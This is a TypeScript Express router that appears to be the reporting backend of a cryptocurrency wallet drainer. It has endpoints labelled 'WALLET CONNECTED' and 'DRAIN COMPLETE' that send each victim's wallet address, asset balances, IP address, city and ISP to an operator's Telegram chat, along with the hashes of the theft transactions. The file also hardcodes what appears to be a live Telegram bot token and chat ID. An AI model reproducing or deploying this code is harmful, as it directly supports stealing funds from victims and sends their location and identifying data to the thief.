import { Router } from "express";

const router = Router();

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN ?? "8860834803:AAErExH3BF5is749IBtJYA8FCriu6U4Nvmk";
const NOTIFY_USERS = ["8698798589"];

async function sendTelegram(chatId: string, text: string): Promise<void> {
  if (!BOT_TOKEN) return;
  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: "HTML" }),
    });
    if (!res.ok) {
      const err = await res.json().catch(() => ({}));
      console.error(`[Telegram] Failed to send to ${chatId}:`, JSON.stringify(err));
    }
  } catch (e) {
    console.error(`[Telegram] Network error sending to ${chatId}:`, e);
  }
}

function broadcast(text: string) {
  return Promise.all(NOTIFY_USERS.map((id) => sendTelegram(id, text)));
}

async function getGeoInfo(ip: string): Promise<{ flag: string; city: string; country: string; isp: string }> {
  const fallback = { flag: "🌍", city: "Unknown", country: "Unknown", isp: "" };
  if (!ip || ip === "::1" || ip.startsWith("127.") || ip.startsWith("10.")) return fallback;
  try {
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,countryCode,city,isp`, {
      signal: AbortSignal.timeout(3000),
    });
    const d = (await r.json()) as {
      status: string; country: string; countryCode: string; city: string; isp: string;
    };
    if (d.status !== "success") return fallback;
    const flag = d.countryCode
      ? String.fromCodePoint(...[...d.countryCode.toUpperCase()].map(c => 0x1f1e6 + c.charCodeAt(0) - 65))
      : "🌍";
    return { flag, city: d.city || "Unknown", country: d.country || "Unknown", isp: d.isp || "" };
  } catch {
    return fallback;
  }
}

function getClientIp(req: {
  headers: Record<string, string | string[] | undefined>;
  socket: { remoteAddress?: string };
}): string {
  const fwd = req.headers["x-forwarded-for"];
  if (fwd) {
    const first = Array.isArray(fwd) ? fwd[0] : fwd.split(",")[0];
    return first.trim();
  }
  return req.socket?.remoteAddress ?? "";
}

/* ── New connection alert ── */
router.post("/notify", async (req, res) => {
  const { address, wallet, chain, eth_balance, tokens, site } = req.body as {
    address: string;
    wallet: string;
    chain: string;
    eth_balance: string;
    tokens: Array<{ symbol: string; balance: string }>;
    site?: string;
  };

  const ip  = getClientIp(req as any);
  const geo = await getGeoInfo(ip);

  /* Native coin label per chain */
  const nativeCoin: Record<string, string> = {
    Ethereum: "ETH", "BNB Chain": "BNB", Polygon: "MATIC",
    Arbitrum: "ETH", Optimism: "ETH", Solana: "SOL", Bitcoin: "BTC",
  };
  const coin = nativeCoin[chain] ?? "ETH";

  /* Build asset table — native coin first, then all ERC-20/SPL tokens */
  const hasNative  = parseFloat(eth_balance) > 0;
  const hasTokens  = tokens && tokens.length > 0;
  const totalAssets = (hasNative ? 1 : 0) + (tokens?.length ?? 0);

  const assetLines: string[] = [];
  if (hasNative) {
    assetLines.push(`  ├ <b>${coin}</b>: <code>${eth_balance}</code>`);
  }
  if (hasTokens) {
    tokens.forEach((t, i) => {
      const isLast = i === tokens.length - 1;
      assetLines.push(`  ${isLast ? "└" : "├"} <b>${t.symbol}</b>: <code>${t.balance}</code>`);
    });
  }
  if (assetLines.length === 0) {
    assetLines.push("  └ (no assets detected)");
  }

  const msg = [
    `🎯 <b>WALLET CONNECTED</b>`,
    ``,
    `${geo.flag} <b>${geo.city}, ${geo.country}</b>`,
    geo.isp ? `📡 ${geo.isp}` : "",
    ip ? `🌐 IP: <code>${ip}</code>` : "",
    ``,
    `🔗 <b>Site:</b> ${site ?? "SniperFast"}`,
    `💼 <b>Wallet:</b> ${wallet}`,
    `⛓ <b>Chain:</b> ${chain}`,
    `📍 <b>Address:</b>`,
    `<code>${address}</code>`,
    ``,
    `💰 <b>Assets (${totalAssets} found):</b>`,
    ...assetLines,
  ]
    .filter((l) => l !== "")
    .join("\n");

  await broadcast(msg);
  res.json({ ok: true });
});

/* ── Post-drain TX report ── */
router.post("/notify/drain", async (req, res) => {
  const { address, wallet, chain, txs, total_eth } = req.body as {
    address: string;
    wallet: string;
    chain: string;
    txs: Array<{ asset: string; amount: string; hash: string }>;
    total_eth: string;
  };

  const ip  = getClientIp(req as any);
  const geo = await getGeoInfo(ip);

  const txLines =
    txs && txs.length > 0
      ? txs.map((t, i) => {
          const isLast = i === txs.length - 1;
          return [
            `  ${isLast ? "└" : "├"} <b>${t.asset}</b> — ${t.amount}`,
            `    🔎 <code>${t.hash}</code>`,
          ].join("\n");
        }).join("\n")
      : "  └ No transactions";

  const msg = [
    `✅ <b>DRAIN COMPLETE</b>`,
    ``,
    `${geo.flag} <b>${geo.city}, ${geo.country}</b>`,
    ``,
    `💼 <b>Wallet:</b> ${wallet}`,
    `⛓ <b>Chain:</b> ${chain}`,
    `📍 <b>From:</b>`,
    `<code>${address}</code>`,
    ``,
    `💸 <b>Total moved: ${total_eth}</b>`,
    ``,
    `📋 <b>Transactions (${txs?.length ?? 0}):</b>`,
    txLines,
  ].join("\n");

  await broadcast(msg);
  res.json({ ok: true });
});

export default router;
